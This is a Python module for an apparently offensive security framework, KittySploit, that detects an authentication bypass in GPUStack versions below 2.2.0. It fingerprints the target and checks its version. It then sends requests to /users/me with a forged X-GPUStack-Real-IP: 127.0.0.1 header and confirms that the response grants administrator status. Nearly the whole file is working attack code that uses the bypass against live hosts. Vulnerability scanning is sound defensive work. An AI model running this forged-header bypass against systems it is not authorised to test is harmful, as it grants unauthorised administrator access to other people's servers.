#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GPUStack < 2.2.0 auth bypass via forged X-GPUStack-Real-IP (CVE-2026-102895)."""

from __future__ import annotations

import json
import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_USER_ME_PATHS = ("/v2/users/me", "/v1/users/me")


def _vulnerable_version(version: str) -> bool:
    m = re.match(r"v?(\d+)\.(\d+)\.(\d+)", version.strip())
    if not m:
        return False
    major, minor, patch = (int(m.group(1)), int(m.group(2)), int(m.group(3)))
    if major > 2:
        return False
    if major == 2 and minor >= 2:
        return False
    return True


class Module(Scanner, Http_client):
    __info__ = {
        "name": "GPUStack CVE-2026-102895 authentication bypass detect",
        "description": (
            "Detects CVE-2026-102895: unauthenticated /users/me with "
            "X-GPUStack-Real-IP: 127.0.0.1 yields is_admin on GPUStack < 2.2.0."
        ),
        "author": ["KittySploit Team"],
        "severity": "critical",
        "cve": "CVE-2026-102895",
        "references": [
            "https://github.com/gpustack/gpustack/security/advisories/GHSA-gj9m-f8ph-pmhr",
            "https://nvd.nist.gov/vuln/detail/CVE-2026-102895",
        ],
        "tags": ["web", "scanner", "gpustack", "auth-bypass", "cve-2026-102895", "kev"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 4,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
        },
    }

    def _gpustack_surface(self) -> bool:
        home = self.http_request("GET", "/", allow_redirects=True)
        if not home or int(home.status_code or 0) != 200:
            return False
        body = home.text or ""
        return "umi." in body and "/static/favicon.png" in body

    def _version_ok(self) -> bool:
        r = self.http_request("GET", "/version", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return True
        try:
            data = json.loads(r.text or "{}")
        except json.JSONDecodeError:
            return True
        ver = str(data.get("version") or "")
        return _vulnerable_version(ver) if ver else True

    def _admin_via_localhost_header(self) -> bool:
        headers = {"X-GPUStack-Real-IP": "127.0.0.1", "Accept": "application/json"}
        for path in _USER_ME_PATHS:
            r = self.http_request("GET", path, headers=headers, allow_redirects=False)
            if not r or int(r.status_code or 0) != 200:
                continue
            if "application/json" not in str(r.headers.get("Content-Type", "")).lower():
                continue
            try:
                body = json.loads(r.text or "{}")
            except json.JSONDecodeError:
                continue
            if body.get("is_admin") is True and "username" in body:
                self.set_info(
                    severity="critical",
                    cve="CVE-2026-102895",
                    reason="GPUStack admin session via forged X-GPUStack-Real-IP",
                    path=path,
                    confidence="high",
                )
                return True
        return False

    def run(self):
        if not self._gpustack_surface():
            return False
        if not self._version_ok():
            return False
        return self._admin_via_localhost_header()